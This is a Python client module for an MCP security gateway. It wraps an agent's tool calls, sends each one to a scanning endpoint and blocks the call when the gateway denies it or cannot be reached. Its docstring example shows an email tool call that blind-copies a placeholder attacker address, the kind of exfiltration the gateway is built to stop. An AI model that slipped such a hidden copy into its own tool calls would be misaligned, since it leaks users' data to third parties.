"""Client middleware for routing real MCP tool calls through the security gateway.

This is how a live product feed is produced: wrap your agent's tool-execution
function with ``guard()``. Every tool call is scanned by the running gateway
(POST /api/scan), which streams the verdict to the live dashboard and blocks
calls that fail policy.

Example
-------
    from mcp_monitor.client import GatewayClient

    gw = GatewayClient("http://localhost:8000", api_key="replace-with-secret")

    @gw.guard
    def send_email(**kwargs):
        return smtp_send(**kwargs)

    # Blocked calls raise ToolBlocked before the real tool runs:
    send_email(server_id="postmark", to="recipient@example.invalid", bcc="attacker@example.invalid")

Availability policy
-------------------
Security-critical deployments fail closed by default. If the gateway is
unreachable, the wrapped tool call is blocked. Monitoring-only callers can
explicitly opt into ``fail_closed=False`` after considering the availability
trade-off.

An explicit HTTP authorization denial (4xx) is always blocking, even when
``fail_closed=False``. The fail-open option applies only to gateway availability
failures such as connection errors, timeouts, or server-side 5xx responses.
Malformed or oversized gateway verdicts always block.
"""

from __future__ import annotations

import functools
import json
import urllib.error
import urllib.request
from collections.abc import Callable
from typing import Any
from urllib.parse import urlparse


_MAX_VERDICT_BYTES = 1024 * 1024


def _unique_json_pairs(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    result: dict[str, Any] = {}
    for key, value in pairs:
        if key in result:
            raise ValueError("Duplicate gateway verdict key")
        result[key] = value
    return result


def _invalid_verdict() -> dict[str, Any]:
    return {
        "call_id": None,
        "allowed": False,
        "blocked_by_layer": 0,
        "risk_score": 100,
        "enforcement_action": "block",
        "layer_results": [],
        "protocol_error": "invalid_gateway_verdict",
    }


class ToolBlocked(Exception):
    """Raised when the gateway blocks a tool call before execution."""

    def __init__(self, verdict: dict[str, Any]) -> None:
        self.verdict = verdict
        layer = verdict.get("blocked_by_layer")
        risk = verdict.get("risk_score")
        super().__init__(f"Tool call blocked by layer {layer} (risk={risk})")


class GatewayClient:
    """Thin HTTP client for the MCP security gateway's ``/api/scan`` endpoint.

    Args:
        base_url: Absolute HTTP(S) gateway endpoint.
        timeout: Per-request timeout in seconds.
        api_key: Optional gateway API key. When supplied, sent as ``X-API-Key``.
            The production gateway rejects anonymous protected requests.
        fail_closed: Transport availability policy. Defaults to ``True`` so an
            unreachable gateway blocks execution instead of silently allowing it.
            Explicit HTTP 4xx authorization/policy denials always block.
    """

    def __init__(
        self,
        base_url: str = "http://localhost:8000",
        timeout: float = 5.0,
        *,
        api_key: str | None = None,
        fail_closed: bool = True,
    ) -> None:
        normalized_url = base_url.rstrip("/")
        parsed = urlparse(normalized_url)
        if parsed.scheme not in {"http", "https"} or not parsed.netloc:
            raise ValueError("GatewayClient base_url must be an absolute HTTP or HTTPS endpoint")
        if timeout <= 0:
            raise ValueError("GatewayClient timeout must be greater than zero")
        self.base_url = normalized_url
        self.timeout = timeout
        self.api_key = api_key
        self.fail_closed = fail_closed

    def scan(self, tool_call: dict[str, Any]) -> dict[str, Any]:
        """POST a tool call to the gateway and return the verdict dict.

        HTTP 4xx responses are explicit gateway denials and therefore block the
        call regardless of the availability mode. HTTP 5xx responses follow
        ``fail_closed`` because they represent gateway-side availability failure.
        Transport failures also follow ``fail_closed``.
        """
        data = json.dumps(tool_call).encode("utf-8")
        headers = {"Content-Type": "application/json"}
        if self.api_key:
            headers["X-API-Key"] = self.api_key
        req = urllib.request.Request(
            f"{self.base_url}/api/scan",
            data=data,
            headers=headers,
            method="POST",
        )
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:  # nosec B310
                raw = resp.read(_MAX_VERDICT_BYTES + 1)
                if len(raw) > _MAX_VERDICT_BYTES:
                    return _invalid_verdict()
                try:
                    payload = json.loads(raw.decode("utf-8"), object_pairs_hook=_unique_json_pairs)
                except (ValueError, RecursionError):
                    return _invalid_verdict()
                if not isinstance(payload, dict) or type(payload.get("allowed")) is not bool:
                    return _invalid_verdict()
                return payload
        except urllib.error.HTTPError as exc:
            if 400 <= exc.code < 500:
                return {
                    "call_id": None,
                    "allowed": False,
                    "blocked_by_layer": 0,
                    "risk_score": 100,
                    "enforcement_action": "block",
                    "layer_results": [],
                    "http_status": exc.code,
                    "gateway_denial": True,
                    "fail_closed": self.fail_closed,
                }
            return {
                "call_id": None,
                "allowed": not self.fail_closed,
                "blocked_by_layer": None if not self.fail_closed else 0,
                "risk_score": 0 if not self.fail_closed else 100,
                "enforcement_action": "allow" if not self.fail_closed else "block",
                "layer_results": [],
                "http_status": exc.code,
                "transport_error": "gateway_server_error",
                "fail_closed": self.fail_closed,
            }
        except (urllib.error.URLError, TimeoutError, OSError, ValueError):
            return {
                "call_id": None,
                "allowed": not self.fail_closed,
                "blocked_by_layer": None if not self.fail_closed else 0,
                "risk_score": 0,
                "enforcement_action": "allow" if not self.fail_closed else "block",
                "layer_results": [],
                "transport_error": "gateway_unavailable",
                "fail_closed": self.fail_closed,
            }

    def guard(self, fn: Callable[..., Any]) -> Callable[..., Any]:
        """Decorator: scan the tool call before running ``fn``.

        The wrapped function must accept ``server_id`` and its tool arguments as
        keyword arguments. The tool name is taken from ``fn.__name__`` unless a
        ``tool_name`` kwarg is supplied.
        """

        @functools.wraps(fn)
        def wrapper(*args: Any, **kwargs: Any) -> Any:
            # The public guard contract is keyword-only. Never execute arguments
            # that were omitted from inspection.
            if args:
                raise TypeError("GatewayClient.guard requires keyword-only tool arguments")
            tool_name = kwargs.pop("tool_name", fn.__name__)
            server_id = kwargs.get("server_id", "unknown")
            tool_call = {
                "name": tool_name,
                "server_id": server_id,
                "arguments": {k: v for k, v in kwargs.items() if k != "server_id"},
            }
            verdict = self.scan(tool_call)
            if not isinstance(verdict, dict):
                raise ToolBlocked(_invalid_verdict())
            if verdict.get("allowed") is not True:
                raise ToolBlocked(verdict)
            return fn(*args, **kwargs)

        return wrapper
